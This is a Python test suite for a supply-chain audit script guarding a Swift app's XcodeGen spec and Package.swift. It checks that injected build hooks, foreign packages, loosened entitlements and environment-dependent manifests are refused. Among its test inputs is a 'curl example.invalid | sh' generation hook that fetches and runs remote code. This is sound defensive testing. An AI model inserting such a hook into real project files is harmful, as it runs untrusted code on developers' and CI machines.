""".github/scripts/assert-no-dependencies.sh (`mise run audit:dependencies`), run as it is in a scratch copy of the files
it reads, with a stand-in `swift` that answers `swift package dump-package`.

Its checks of Apps/project.yml were four `grep`s. An end-to-end audit (docs/06-adversarial-review.md Z103) wrote a
spec with each of the things below in it and none was reported: shell at generation and at build time, files no check
reads, native sources from outside Apps/, a remote package in flow style, and the memory-safety setting quoted or
simply deleted. The spec is now parsed and held to an allowlist (.github/scripts/yaml-audit.py); every case is a
test. The manifest half (Z104) is here too: a Package.swift that reads its environment, or puts a target back in
the Swift 5 language mode."""

import json
import os
import re
import shutil
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import support  # noqa: E402
from test_autofill_extension import load_spec  # noqa: E402

SCRIPT = os.path.join(support.ROOT, ".github", "scripts", "assert-no-dependencies.sh")
CRYPTO = {
    "sourceControl": [
        {
            "identity": "swift-crypto",
            "location": {"remote": [{"urlString": "https://github.com/apple/swift-crypto.git"}]},
            "requirement": {"exact": ["4.5.2"]},
        }
    ]
}

# `swift package dump-package`: prints $STUB_MANIFEST, or $STUB_FUZZ_MANIFEST for the package in Fuzz/.
FAKE_SWIFT = r"""#!/usr/bin/env python3
import os, sys
fuzz = sys.argv[1:] == ["package", "--package-path", "Fuzz", "dump-package"]
assert fuzz or sys.argv[1:] == ["package", "dump-package"], sys.argv
sys.stdout.write(open(os.environ["STUB_FUZZ_MANIFEST" if fuzz else "STUB_MANIFEST"], encoding="utf-8").read())
"""


def manifest(**changes):
    """What `swift package dump-package` prints for a manifest the script accepts, with changes laid over it."""
    target = {"name": "WatchwordModel", "type": "regular", "dependencies": [], "settings": []}
    return {"dependencies": [CRYPTO], "targets": [target], "swiftLanguageVersions": ["6"], **changes}


class TripwireTestCase(support.ScriptTestCase):
    def setUp(self):
        super().setUp()
        self.install("swift", FAKE_SWIFT)
        for name in ("Package.swift", "Package.resolved", os.path.join("Apps", "project.yml")):
            os.makedirs(os.path.dirname(self.path(name)), exist_ok=True)
            shutil.copy(os.path.join(support.ROOT, name), self.path(name))
        self.dump(manifest())

    def dump(self, document):
        self.write("manifest.json", json.dumps(document))

    def edit(self, name, old, new):
        """Replaces the one place old appears in the scratch copy of name."""
        with open(self.path(name), encoding="utf-8") as handle:
            text = handle.read()
        self.assertEqual(text.count(old), 1, f"{old!r} should appear once in {name}")
        self.write(name, text.replace(old, new))

    def run_script(self, *arguments):
        return self.run_process(["bash", SCRIPT, *arguments], STUB_MANIFEST=self.path("manifest.json"))

    def assert_refused(self, *expected):
        result = self.run_script()
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        for text in expected:
            self.assertIn(text, result.stdout)
        return result.stdout

    def assert_passes(self):
        result = self.run_script()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class AppSpecTests(TripwireTestCase):
    SPEC = os.path.join("Apps", "project.yml")
    IOS_SOURCES = "    platform: iOS\n    sources:\n      - path: iOS\n"
    IOS_TARGET = "  Watchword-iOS:\n    templates: [WatchwordApp]\n"

    def spec(self, old, new):
        self.edit(self.SPEC, old, new)

    def append(self, text):
        with open(self.path(self.SPEC), "a", encoding="utf-8") as handle:
            handle.write(text)

    def test_the_repository_s_spec_passes(self):
        self.assert_passes()

    def test_shell_at_generation_time_is_refused(self):
        for key in ("preGenCommand", "postGenCommand"):
            with self.subTest(key=key):
                self.setUp()
                self.spec("options:\n", f"options:\n  {key}: curl example.invalid | sh\n")
                self.assert_refused(f"options.{key} is not permitted")

    def test_shell_at_build_time_is_refused(self):
        cases = {
            "a scheme's build pre-action": (
                "schemes:\n  Watchword-iOS:\n    build:\n",
                "schemes:\n  Watchword-iOS:\n    build:\n      preActions:\n        - script: echo hi\n",
                "schemes.Watchword-iOS.build.preActions is not permitted",
            ),
            "a scheme's test post-action": (
                "    test:\n      config: Debug\n      targets: [WatchwordUITests]\n",
                "    test:\n      config: Debug\n      targets: [WatchwordUITests]\n"
                "      postActions:\n        - script: echo hi\n",
                "schemes.Watchword-iOS.test.postActions is not permitted",
            ),
            "a scheme's archive action": (
                "schemes:\n  Watchword-iOS:\n",
                "schemes:\n  Watchword-iOS:\n    archive:\n      postActions:\n        - script: echo hi\n",
                "schemes.Watchword-iOS.archive is not permitted",
            ),
            "a legacy target": (
                self.IOS_TARGET,
                self.IOS_TARGET + "    legacy:\n      toolPath: /bin/sh\n      arguments: -c 'echo hi'\n",
                "targets.Watchword-iOS.legacy is not permitted",
            ),
        }
        for key in ("preBuildScripts", "postCompileScripts", "postBuildScripts", "buildScripts", "buildRules"):
            cases[key] = (
                self.IOS_TARGET,
                self.IOS_TARGET + f"    {key}:\n      - script: echo hi\n",
                f"targets.Watchword-iOS.{key} is not permitted",
            )
        cases["buildToolPlugins"] = (
            self.IOS_TARGET,
            self.IOS_TARGET + "    buildToolPlugins:\n      - plugin: Evil\n        package: Evil\n",
            "targets.Watchword-iOS.buildToolPlugins is not permitted",
        )
        for name, (old, new, expected) in cases.items():
            with self.subTest(case=name):
                self.setUp()
                self.spec(old, new)
                self.assert_refused(expected)

    def test_an_aggregate_target_s_scripts_are_refused(self):
        self.append("aggregateTargets:\n  Scripts:\n    buildScripts:\n      - script: echo hi\n")
        self.assert_refused("the spec.aggregateTargets is not permitted")

    def test_files_no_check_reads_are_refused(self):
        cases = {
            "include": "include:\n  - ../docs/extra.yml\n",
            "configFiles": "configFiles:\n  Release: ../x.xcconfig\n",
            "fileGroups": "fileGroups:\n  - ../docs\n",
            "projectReferences": "projectReferences:\n  Other:\n    path: ../Other.xcodeproj\n",
            "settingGroups": "settingGroups:\n  loose:\n    OTHER_SWIFT_FLAGS: -Xfrontend -disable-availability-checking\n",
        }
        for key, text in cases.items():
            with self.subTest(key=key):
                self.setUp()
                self.append(text)
                self.assert_refused(f"the spec.{key} is not permitted")
        self.setUp()
        self.spec(self.IOS_TARGET, self.IOS_TARGET + "    configFiles:\n      Release: ../x.xcconfig\n")
        self.assert_refused("targets.Watchword-iOS.configFiles is not permitted")

    def test_sources_from_outside_apps_are_refused(self):
        """A `.m` with a constructor under `../Support` would be compiled into the app and read by no tripwire."""
        for path in ("../docs/native", "../Sources/WatchwordKit", "/tmp/native", "Shared/../../docs", "~/native", "."):
            with self.subTest(path=path):
                self.setUp()
                self.spec(self.IOS_SOURCES, self.IOS_SOURCES + f"      - path: {path}\n")
                self.assert_refused("must be a path inside Apps/")
        self.setUp()
        self.spec("sources: [UITests/Shared, UITests/iOS,", "sources: [../docs/native, UITests/Shared, UITests/iOS,")
        self.assert_refused("must be a path inside Apps/")
        # A path's other attributes are how a file gets compiled as something else, or with flags of its own.
        self.setUp()
        self.spec(self.IOS_SOURCES, self.IOS_SOURCES + "        compilerFlags: -DDEBUG\n")
        self.assert_refused("sources[0].compilerFlags is not permitted")

    def test_the_files_from_outside_apps_are_named_exactly(self):
        for path in ("../Tests/WatchwordAppleServicesTests/SystemKeychainStoreTests.swift",
                     "../Sources/WatchwordTestSupport/KeychainStoreContract.swift",
                     "../Sources/WatchwordTestSupport/ContractDeclaration.swift"):
            for other in (os.path.dirname(path), os.path.dirname(path) + "/Fakes.swift"):
                with self.subTest(path=path, other=other):
                    self.setUp()
                    self.spec(path, other)
                    self.assert_refused("must be a path inside Apps/")

    def test_ci_builds_the_keychain_contract_and_only_the_signed_scheme_runs_it(self):
        """Every test of it fails in a host with no entitlement, which is all CI and `app:test macos` can sign. So the
        scheme they test builds the bundle for testing, which is what keeps it compiling, and does not test it: no
        unsigned run reports the contract, as run or as skipped."""
        bundle = "WatchwordKeychainContractTests"
        schemes = load_spec(os.path.join(support.ROOT, "Apps", "project.yml"))["schemes"]
        self.assertEqual([name for name, scheme in schemes.items() if bundle in scheme["test"]["targets"]],
                         ["WatchwordKeychainTests"])
        self.assertEqual({name: scheme["build"]["targets"][bundle] for name, scheme in schemes.items()
                          if bundle in scheme["build"]["targets"]},
                         {"Watchword-macOS": ["test"], "WatchwordKeychainTests": ["test"]})

    def test_any_package_but_the_repository_s_own_is_refused(self):
        own = "packages:\n  Watchword:\n    path: ..\n"
        cases = {
            "a remote package in flow style": own + "  Evil: {url: https://example.invalid/evil, from: 1.0.0}\n",
            "a remote package in block style": own + "  Evil:\n    url: https://example.invalid/evil\n    from: 1.0.0\n",
            "a GitHub shorthand": own + "  Evil:\n    github: evil/evil\n    exactVersion: 1.0.0\n",
            "a second local package": own + "  Vendored:\n    path: ../vendored\n",
            "a quoted key in flow style": own + '  Vendored: {"path": ../vendored}\n',
            "a quoted key in block style": own + '  Vendored:\n    "path": ../vendored\n',
            "the package moved": "packages:\n  Watchword:\n    path: ../vendored\n",
            "the package made remote": "packages:\n  Watchword:\n    url: https://example.invalid/watchword\n",
        }
        for name, text in cases.items():
            with self.subTest(case=name):
                self.setUp()
                self.spec(own, text)
                self.assert_refused("Apps/project.yml")

    def test_an_escaped_key_is_refused(self):
        self.spec(self.IOS_TARGET, self.IOS_TARGET + '    "preBuild\\x53cripts":\n      - script: echo hi\n')
        self.assert_refused("expected `key: value` with a plain key")

    def test_the_memory_safety_settings_must_be_present_and_on(self):
        """Finding: only a bare `NO` or `false` was refused, so `"NO"` in quotes passed, and so did deleting the line,
        after which nothing checks the app and extension code for unmarked unsafe constructs."""
        for setting in ("SWIFT_STRICT_MEMORY_SAFETY", "SWIFT_TREAT_WARNINGS_AS_ERRORS", "ENABLE_USER_SCRIPT_SANDBOXING"):
            for value in ('"NO"', "NO", "false", "'NO'", "no", '""', "[YES, NO]"):
                with self.subTest(setting=setting, value=value):
                    self.setUp()
                    self.spec(f"    {setting}: YES\n", f"    {setting}: {value}\n")
                    self.assert_refused(f"settings.base.{setting} must be YES")
            with self.subTest(setting=setting, value="deleted"):
                self.setUp()
                self.spec(f"    {setting}: YES\n", "")
                self.assert_refused(f"settings.base.{setting} is required")
        self.setUp()
        self.spec('    SWIFT_VERSION: "6.0"\n', '    SWIFT_VERSION: "5"\n')
        self.assert_refused("settings.base.SWIFT_VERSION must be")
        self.setUp()
        self.spec("    SWIFT_STRICT_CONCURRENCY: complete\n", "    SWIFT_STRICT_CONCURRENCY: minimal\n")
        self.assert_refused("settings.base.SWIFT_STRICT_CONCURRENCY must be complete")

    def test_a_target_cannot_set_what_the_project_requires(self):
        base = "    settings:\n      base:\n        TARGETED_DEVICE_FAMILY: \"1,2\"\n        INFOPLIST_KEY_UISupported"
        self.spec(base, base.replace("        TARGETED", "        SWIFT_STRICT_MEMORY_SAFETY: NO\n        TARGETED"))
        self.assert_refused("targets.Watchword-iOS.settings.base.SWIFT_STRICT_MEMORY_SAFETY is not a build setting")

    def test_compiler_linker_and_condition_settings_are_refused(self):
        for setting in (
            "OTHER_SWIFT_FLAGS: -Xfrontend -disable-availability-checking",
            "OTHER_LDFLAGS: -lz",
            "OTHER_CFLAGS: -DDEBUG",
            "SWIFT_OBJC_BRIDGING_HEADER: Shared/Bridge.h",
            "SWIFT_ACTIVE_COMPILATION_CONDITIONS: DEBUG",
            "GCC_PREPROCESSOR_DEFINITIONS: DEBUG=1",
            "SWIFT_OPTIMIZATION_LEVEL: -Onone",
            "HEADER_SEARCH_PATHS: ../docs",
        ):
            with self.subTest(setting=setting):
                self.setUp()
                self.spec("    DEAD_CODE_STRIPPING: YES\n", f"    DEAD_CODE_STRIPPING: YES\n    {setting}\n")
                self.assert_refused(f"settings.base.{setting.split(':')[0]} is not a build setting")

    def test_settings_for_one_configuration_are_refused(self):
        """How DEBUG, and with it the `--uitest` switch, would be defined for a Release build."""
        self.spec(
            "settings:\n  base:\n",
            "settings:\n  configs:\n    Release:\n      SWIFT_ACTIVE_COMPILATION_CONDITIONS: DEBUG\n  base:\n",
        )
        self.assert_refused("settings.configs is not permitted")
        self.setUp()
        self.append("configs:\n  Release: debug\n")
        self.assert_refused("the spec.configs is not permitted")

    def test_prebuilt_and_foreign_dependencies_are_refused(self):
        embedded = "    dependencies:\n      - target: AutoFillExtension-iOS\n        embed: true\n"
        for dependency in (
            "      - framework: Vendor/Evil.framework\n",
            "      - sdk: libz.tbd\n",
            "      - carthage: Evil\n",
            "      - bundle: Evil.bundle\n",
            "      - package: Evil\n        product: Evil\n",
            "      - package: Watchword\n        product: WatchwordTestSupport\n",
            "      - package: Watchword\n        product: WatchwordLinuxServices\n",
            "      - package: Watchword\n        product: WatchwordCommonServicesTestSupport\n",
            "      - package: Watchword\n        product: WatchwordAppleServicesTestSupport\n",
            # Found by the review of this change: any name passed, swift-crypto's own products among them, and
            # CryptoExtras compiles BoringSSL into whatever links it.
            "      - package: Watchword\n        product: CryptoExtras\n",
            "      - package: Watchword\n        product: Crypto\n",
            "      - package: Watchword\n        product: Watchword-Fuzz\n",
            "      - package: Watchword\n",
            "      - target: Nowhere\n",
            "      - target: AutoFillExtension-iOS\n        link: false\n",
        ):
            with self.subTest(dependency=dependency.strip()):
                self.setUp()
                self.spec(embedded, embedded + dependency)
                self.assert_refused("targets.Watchword-iOS.dependencies[1]")

    def test_the_app_gets_the_file_writing_services_from_the_composition_alone(self):
        """A target that linked them could build a store over a file-attribute policy that protects nothing
        (docs/02-architecture.md §6), so none may, through a template either."""
        linked = "      - package: Watchword\n        product: WatchwordCommonServices\n"
        refused = "`WatchwordCommonServices` is not a product an app may link"
        for place, expected in (
            ("  WatchwordApp:\n", f"targetTemplates.WatchwordApp.dependencies[0].product {refused}"),
            ("  Watchword-iOS:\n", f"targets.Watchword-iOS.dependencies[0].product {refused}"),
            ("  Watchword-macOS:\n", f"targets.Watchword-macOS.dependencies[0].product {refused}"),
            ("  AutoFillExtension-iOS:\n", "an app extension may not link `WatchwordCommonServices`"),
            ("  AutoFillExtension-macOS:\n", "an app extension may not link `WatchwordCommonServices`"),
        ):
            with self.subTest(place=place.strip()):
                self.setUp()
                with open(self.path(self.SPEC), encoding="utf-8") as handle:
                    before, start, after = handle.read().partition("\n" + place)  # the target, not its scheme
                key = "    dependencies:\n"
                self.write(self.SPEC, before + start + after.replace(key, key + linked, 1))
                self.assert_refused(expected)

    def test_no_file_of_the_apps_imports_the_file_writing_services(self):
        """Not linking them is not enough: a module that WatchwordAppleServices brings along may be found by an import
        that nothing links."""
        imports = re.compile(r"\bimport\s+(?:[a-z]+\s+)?(?:WatchwordCommonServices|WatchwordLinuxServices)\b")
        read = 0
        for folder, _, names in os.walk(os.path.join(support.ROOT, "Apps")):
            for name in names:
                if name.endswith(".swift"):
                    read += 1
                    with open(os.path.join(folder, name), encoding="utf-8") as handle:
                        self.assertIsNone(imports.search(handle.read()), os.path.join(folder, name))
        self.assertGreater(read, 0)

    def test_a_missing_spec_is_a_failure_not_a_pass(self):
        """Found by the review of this change: without Apps/project.yml the allowlist was skipped and the script
        printed its all-clear, so deleting or renaming the spec was the quietest way past it."""
        os.remove(self.path(self.SPEC))
        self.assert_refused("Apps/ exists without Apps/project.yml")
        os.rename(self.path("Apps"), self.path("NotApps"))
        self.assert_passes()

    def test_a_value_taken_from_the_environment_is_refused(self):
        self.spec("  bundleIdPrefix: com.benchside\n", "  bundleIdPrefix: ${BUNDLE_PREFIX}\n")
        self.assert_refused("expanded from the environment when the project is generated")

    def test_outgoing_connections_are_the_mac_app_s_alone(self):
        """The breach checks need `com.apple.security.network.client` on the Mac app. The AutoFill extension answers
        pages and has no use for the network, so an entitlement that reached it, or any other target, is refused."""
        network = "        com.apple.security.network.client: true\n"
        with open(self.path(self.SPEC), encoding="utf-8") as handle:
            self.assertEqual(handle.read().count(network), 1)
        for path in (
            "AutoFill/AutoFill-macOS.entitlements",
            "AutoFill/AutoFill-iOS.entitlements",
            "iOS/Watchword.entitlements",
            "KeychainHost/WatchwordKeychainHost.entitlements",
        ):
            with self.subTest(path=path):
                self.setUp()
                own = f"      path: {path}\n      properties:\n"
                self.spec(own, own + network)
                self.assert_refused("only targets.Watchword-macOS may have this entitlement")

    MAC_EXTENSION = "      path: AutoFill/AutoFill-macOS.entitlements\n"

    def test_a_target_signed_with_another_s_entitlements_is_refused(self):
        """What the audit reads under a target must be what the target is signed with. XcodeGen writes one file for each
        path, so an extension that names the app's file, or an Info.plist that names an entitlements file, would leave
        the extension with entitlements the audit read under another name, or did not read as entitlements at all."""
        app = "macOS/Watchword.entitlements"
        own_file = "is not that target's own file"
        for path in (app, app.swapcase(), "macOS/./Watchword.entitlements", "AutoFill/Other.entitlements"):
            with self.subTest(path=path):
                self.setUp()
                self.spec(self.MAC_EXTENSION, f"      path: {path}\n")
                self.assert_refused("targets.AutoFillExtension-macOS.entitlements.path", own_file)
        self.setUp()
        self.spec(f"      path: {app}\n", "      path: AutoFill/Other.entitlements\n")
        self.assert_refused("targets.Watchword-macOS.entitlements.path", own_file)

    def test_a_new_target_with_entitlements_is_refused_until_named(self):
        self.spec(
            "\nschemes:\n",
            "\n  Another:\n    type: application\n    platform: macOS\n    sources: [Another]\n    entitlements:\n"
            "      path: Another/Another.entitlements\n      properties: {}\n\nschemes:\n",
        )
        self.assert_refused("targets.Another.entitlements.path", "is not that target's own file")

    def test_two_generated_files_at_one_path_are_refused(self):
        own = "      path: AutoFill/Info-macOS.plist\n"
        for path, first in (
            ("AutoFill/AutoFill-macOS.entitlements", None),
            ("autofill/autofill-MACOS.entitlements", None),
            ("macOS/Watchword.entitlements", "targets.Watchword-macOS.entitlements.path"),
            ("AutoFill/info-ios.plist", "targets.AutoFillExtension-iOS.info.path"),
        ):
            with self.subTest(path=path):
                self.setUp()
                self.spec(own, f"      path: {path}\n")
                self.assert_refused("is the same file as " + (first or "targets.AutoFillExtension-macOS.info.path"))

    def test_an_entitlement_in_an_info_plist_is_refused(self):
        own = "      path: AutoFill/Info-macOS.plist\n      properties:\n"
        for lines, name in (
            ("        com.apple.security.network.client: true\n", "com.apple.security.network.client"),
            ("        com.apple.Security.network.server: true\n", "com.apple.Security.network.server"),
            ("        keychain-access-groups: [a]\n", "keychain-access-groups"),
            ("        Nested:\n          com.apple.security.app-sandbox: true\n", "com.apple.security.app-sandbox"),
        ):
            with self.subTest(name=name):
                self.setUp()
                self.spec(own, own + lines)
                self.assert_refused(f"targets.AutoFillExtension-macOS.info.properties: {name} is an entitlement")

    def test_a_template_that_generates_a_file_is_refused(self):
        own = "  WatchwordApp:\n    type: application\n"
        for key, path in (("entitlements", "Shared/App.entitlements"), ("info", "Shared/Info.plist")):
            with self.subTest(key=key):
                self.setUp()
                self.spec(own, own + f"    {key}:\n      path: {path}\n      properties: {{}}\n")
                self.assert_refused(f"targetTemplates.WatchwordApp.{key}: a template generates no file")

    def test_the_holder_of_outgoing_connections_is_an_application(self):
        target = "  Watchword-macOS:\n    templates: [WatchwordApp]\n"
        wanted = "targets.Watchword-macOS may have the entitlement com.apple.security.network.client"
        self.spec(target, target + "    type: app-extension\n")
        self.assert_refused(wanted)
        self.setUp()
        self.spec("  WatchwordApp:\n    type: application\n", "  WatchwordApp:\n    type: app-extension\n")
        self.assert_refused(wanted)
        self.setUp()
        self.spec("  WatchwordApp:\n    type: application\n", "  WatchwordApp:\n")
        self.assert_refused(wanted)

    def test_an_entitlement_that_is_text_is_refused(self):
        """`"true"` is a word in YAML, and the file it generates would hold a string where the system reads a
        boolean."""
        for name in ("com.apple.security.app-sandbox", "com.apple.security.network.client"):
            for value in ('"true"', "'true'", "|-\n          true", ">-\n          true"):
                with self.subTest(name=name, value=value):
                    self.setUp()
                    own = "      path: macOS/Watchword.entitlements\n      properties:\n"
                    with open(self.path(self.SPEC), encoding="utf-8") as handle:
                        text = handle.read()
                    start = text.index(own)
                    line = f"        {name}: true\n"
                    end = text.index(line, start) + len(line)
                    self.spec(text[start:end], text[start:end - len("true\n")] + value + "\n")
                    self.assert_refused(f"{name} must be true, or absent, and written without quotes")

    EXTENSION = "  AutoFillExtension-macOS:\n    type: app-extension\n    platform: macOS\n    sources:\n"

    def extension(self, old, new):
        """Edits the Mac extension's part of the spec, where old appears once."""
        with open(self.path(self.SPEC), encoding="utf-8") as handle:
            text = handle.read()
        start = text.index(self.EXTENSION)
        end = text.index("\n  WatchwordUITests:", start)
        self.assertEqual(text[start:end].count(old), 1, old)
        self.spec(text[start:end], text[start:end].replace(old, new))

    def test_an_app_extension_that_claims_another_capability_is_refused(self):
        """A page can start the extension, and the system asks it only for what it claims (docs/02-architecture.md
        §9.3). A key added here would open a request this version does not answer."""
        own = "              ProvidesPasswords: true\n"
        for key in ("ProvidesPasskeys", "ProvidesOneTimeCodes", "ProvidesTextToInsert", "ShowsConfigurationUI",
                    "SupportsConditionalPasskeyRegistration", "SupportsSavePasswordCredentials"):
            with self.subTest(key=key):
                self.setUp()
                self.extension(own, own + f"              {key}: true\n")
                self.assert_refused(f"ASCredentialProviderExtensionCapabilities.{key} is not permitted")
        for changed in ("", '              ProvidesPasswords: "true"\n', "              ProvidesPasswords: false\n"):
            with self.subTest(changed=changed):
                self.setUp()
                self.extension(own, changed)
                self.assert_refused("ASCredentialProviderExtensionCapabilities")

    def test_an_app_extension_of_another_kind_is_refused(self):
        self.extension("com.apple.authentication-services-credential-provider-ui", "com.apple.share-services")
        self.assert_refused("NSExtension.NSExtensionPointIdentifier must be")
        self.setUp()
        self.extension("          NSExtensionAttributes:\n",
                       "          NSExtensionMainStoryboard: Main\n          NSExtensionAttributes:\n")
        self.assert_refused("NSExtension.NSExtensionMainStoryboard is not permitted")
        self.setUp()
        self.extension("          NSExtensionAttributes:\n",
                       "          NSExtensionAttributes:\n            NSExtensionActivationRule: x\n")
        self.assert_refused("NSExtensionAttributes.NSExtensionActivationRule is not permitted")

    def test_an_app_extension_links_and_compiles_only_its_own(self):
        product = "        product: WatchwordAutoFill\n"
        for name in ("WatchwordSync", "WatchwordKit", "WatchwordHygiene", "SecureMemory"):
            with self.subTest(product=name):
                self.setUp()
                self.extension(product, product + f"      - package: Watchword\n        product: {name}\n")
                self.assert_refused(f"an app extension may not link `{name}`")
        self.setUp()
        self.extension(product, product + "      - target: WatchwordKeychainHost\n")
        self.assert_refused("an app extension may not link `None`")
        for path in ("Shared", "Shared/AppModel.swift", "macOS"):
            with self.subTest(path=path):
                self.setUp()
                self.extension("      - path: AutoFillUI\n", f"      - path: AutoFillUI\n      - path: {path}\n")
                self.assert_refused(f"an app extension may not compile `{path}`")

    def test_an_app_extension_takes_nothing_from_a_template(self):
        self.extension(self.EXTENSION, self.EXTENSION.replace("    platform", "    templates: [WatchwordApp]\n    platform"))
        self.assert_refused("an app extension takes nothing from a template")
        self.setUp()
        own = "targetTemplates:\n"
        self.spec(own, own + "  Another:\n    type: app-extension\n    platform: macOS\n")
        self.assert_refused("an app extension is written out as a target, never a template")

    def test_an_entitlement_nobody_named_is_refused(self):
        own = "      path: macOS/Watchword.entitlements\n      properties:\n"
        for name in ("com.apple.security.network.server", "com.apple.security.get-task-allow"):
            with self.subTest(name=name):
                self.setUp()
                self.spec(own, own + f"        {name}: true\n")
                self.assert_refused(
                    f"{name} is not an entitlement the app project may have",
                    "ENTITLEMENT_SWITCHES and ENTITLEMENT_LISTS in yaml-audit.py",
                )

    def test_a_sandbox_switched_off_is_refused(self):
        own = "      path: macOS/Watchword.entitlements\n      properties:\n        com.apple.security.app-sandbox: "
        self.spec(own + "true\n", own + "false\n")
        self.assert_refused("com.apple.security.app-sandbox must be true, or absent", "must have the entitlement")

    def test_a_mac_target_without_the_sandbox_is_refused(self):
        """A deleted line is as good as `false`: without the sandbox no entitlement bounds what the app may reach."""
        for target, path in (
            ("Watchword-macOS", "macOS/Watchword.entitlements"),
            ("AutoFillExtension-macOS", "AutoFill/AutoFill-macOS.entitlements"),
        ):
            with self.subTest(target=target):
                self.setUp()
                own = f"      path: {path}\n      properties:\n"
                self.spec(own + "        com.apple.security.app-sandbox: true\n", own)
                self.assert_refused(f"targets.{target} must have the entitlement com.apple.security.app-sandbox")

    def test_other_kinds_of_target_are_refused(self):
        for kind in ("tool", "framework", "library.dynamic", "bundle", "xpc-service", "[application, tool]"):
            with self.subTest(kind=kind):
                self.setUp()
                self.spec("  WatchwordKeychainHost:\n    type: application\n", f"  WatchwordKeychainHost:\n    type: {kind}\n")
                self.assert_refused("targets.WatchwordKeychainHost.type")

    def test_a_spec_the_reader_cannot_read_is_refused(self):
        for name, old, new in (
            ("an anchor", "options:\n", "options: &options\n"),
            ("a tab", "name: Watchword\n", "name:\tWatchword\n"),
            ("a duplicate key", "name: Watchword\n", "name: Watchword\nname: Other\n"),
            ("a document marker", "name: Watchword\n", "---\nname: Watchword\n"),
        ):
            with self.subTest(case=name):
                self.setUp()
                self.spec(old, new)
                self.assert_refused("reads a subset of YAML")


class ManifestTests(TripwireTestCase):
    def test_a_manifest_as_the_repository_has_it_passes(self):
        self.assert_passes()

    def test_a_manifest_that_reads_its_environment_is_refused(self):
        """Finding: the structural checks read `swift package dump-package`, which is what the manifest evaluates to
        on the machine running the audit. One that adds a dependency only when GITHUB_ACTIONS is unset shows CI a
        clean dump."""
        anchor = "import PackageDescription\n"
        for name, addition, expected in (
            ("Context.environment", 'let ci = Context.environment["GITHUB_ACTIONS"] != nil\n', "must not depend on"),
            ("ProcessInfo", "import Foundation\nlet ci = ProcessInfo.processInfo.environment\n", "nothing else"),
            ("getenv", 'let ci = getenv("GITHUB_ACTIONS") != nil\n', "must not depend on"),
            ("an alias for Context", 'typealias Where = Context\nlet ci = Where.environment["CI"]\n', "must not depend on"),
            ("the checkout's path", 'let runner = #filePath.hasPrefix("/Users/runner")\n', "must not depend on"),
            ("how it was invoked", "let arguments = CommandLine.arguments\n", "must not depend on"),
            ("chance", "let sometimes = Bool.random()\n", "must not depend on"),
            # Found by the review of this change.
            ("a private import", "private import Foundation\n", "nothing else"),
            ("an internal import", "internal import Foundation\n", "nothing else"),
            ("a fileprivate import", "fileprivate import struct Foundation.Date\n", "nothing else"),
            ("an import after a statement", "let zero = 0; import Foundation\n", "nothing else"),
            ("an import behind a block comment", "/*\n// */ import Foundation\n", "block comment"),
            ("a block comment", "let one = 1 /* and a half */\n", "block comment"),
            ("the size of a type", "let wide = MemoryLayout<CLongDouble>.size == 16\n", "must not depend on"),
            ("a random element", "let pick = [true, false].randomElement()!\n", "must not depend on"),
            ("a shuffle", "let order = [1, 2, 3].shuffled()\n", "must not depend on"),
            ("a shuffle in place", "var order = [1, 2]\norder.shuffle()\n", "must not depend on"),
            ("a hash value", 'let odd = "x".hashValue % 2 == 1\n', "must not depend on"),
            ("a hasher", "var hasher = Hasher()\n", "must not depend on"),
            ("a clock", "let now = ContinuousClock.now\n", "must not depend on"),
            ("the home directory", "let home = NSHomeDirectory()\n", "must not depend on"),
            ("the file system", 'let there = FileManager.default.fileExists(atPath: "/Users/runner")\n', "must not depend on"),
            ("a platform conditional", "#if os(Linux)\nlet linux = true\n#endif\n", "must not depend on"),
            ("canImport", "#if canImport(Darwin)\nlet apple = true\n#endif\n", "must not depend on"),
            ("another import", "import Foundation\n", "nothing else"),
            ("an attributed import", "@preconcurrency import Foundation\n", "nothing else"),
            ("an indented import", "  import class Foundation.ProcessInfo\n", "nothing else"),
        ):
            with self.subTest(case=name):
                self.setUp()
                self.edit("Package.swift", anchor, anchor + addition)
                self.assert_refused(expected)

    def test_a_comment_may_mention_them(self):
        anchor = "import PackageDescription\n"
        comment = "// Not `#if os(Linux)`, no Context.environment, one import, no FileManager: one value.\n"
        self.edit("Package.swift", anchor, anchor + comment)
        self.assert_passes()

    def test_the_one_import_is_the_whole_line(self):
        for line in ("import PackageDescription // and nothing more", "import PackageDescription; import Foundation"):
            with self.subTest(line=line):
                self.setUp()
                self.edit("Package.swift", "import PackageDescription\n", line + "\n")
                self.assert_refused("nothing else")

    def test_swift_5_language_mode_is_refused(self):
        """It turns off the data-race checking the actors' invariants rest on."""
        self.dump(manifest(swiftLanguageVersions=["5"]))
        self.assert_refused("swiftLanguageModes must be [.v6]")
        self.dump(manifest(swiftLanguageVersions=["6", "5"]))
        self.assert_refused("swiftLanguageModes must be [.v6]")
        self.dump(manifest(swiftLanguageVersions=None))
        self.assert_refused("swiftLanguageModes must be [.v6]")
        target = {"name": "WatchwordKit", "type": "regular", "dependencies": []}
        target["settings"] = [{"tool": "swift", "kind": {"swiftLanguageMode": {"_0": "5"}}}]
        self.dump(manifest(targets=[target]))
        self.assert_refused("WatchwordKit: setting swiftLanguageMode is not permitted")
        self.assert_refused("listed in `unknown` in .github/scripts/assert-no-dependencies.sh, and docs/07-supply-chain.md §2 says why")

    # Each as `swift package dump-package` prints it (Swift 6.4).
    SETTINGS = (
        {"tool": "linker", "kind": {"linkedLibrary": {"_0": "z"}}},
        {"tool": "linker", "kind": {"linkedFramework": {"_0": "CoreData"}}},
        {"tool": "c", "kind": {"headerSearchPath": {"_0": ".."}}},
        {"tool": "c", "kind": {"define": {"_0": "SQLITE_OMIT_WAL"}}},
        {"tool": "swift", "kind": {"define": {"_0": "DEBUG"}}},
        {"tool": "swift", "kind": {"enableUpcomingFeature": {"_0": "ExistentialAny"}}},
        {"tool": "swift", "kind": {"unsafeFlags": {"_0": ["-lz"]}}},
        {"tool": "swift", "kind": {"aLaterSwiftPMs": {}}, "condition": {"platformNames": ["linux"]}},
        {"tool": "linker"},
    )

    def test_a_target_has_no_setting_of_any_tool(self):
        """`linkedLibrary` is another system library, `headerSearchPath` another header, and neither needs a target."""
        for setting in self.SETTINGS:
            with self.subTest(setting=setting):
                self.dump(manifest(targets=[{"name": "WatchwordKit", "type": "regular", "dependencies": [], "settings": [setting]}]))
                self.assert_refused("WatchwordKit: setting " + (next(iter(setting["kind"])) if "kind" in setting else "of an unknown kind"))

    def test_a_target_or_a_package_holds_nothing_this_does_not_know(self):
        for key, value in (("resources", [{"path": "db.sqlite", "rule": {"copy": {}}}]), ("exclude", ["Hidden.swift"]),
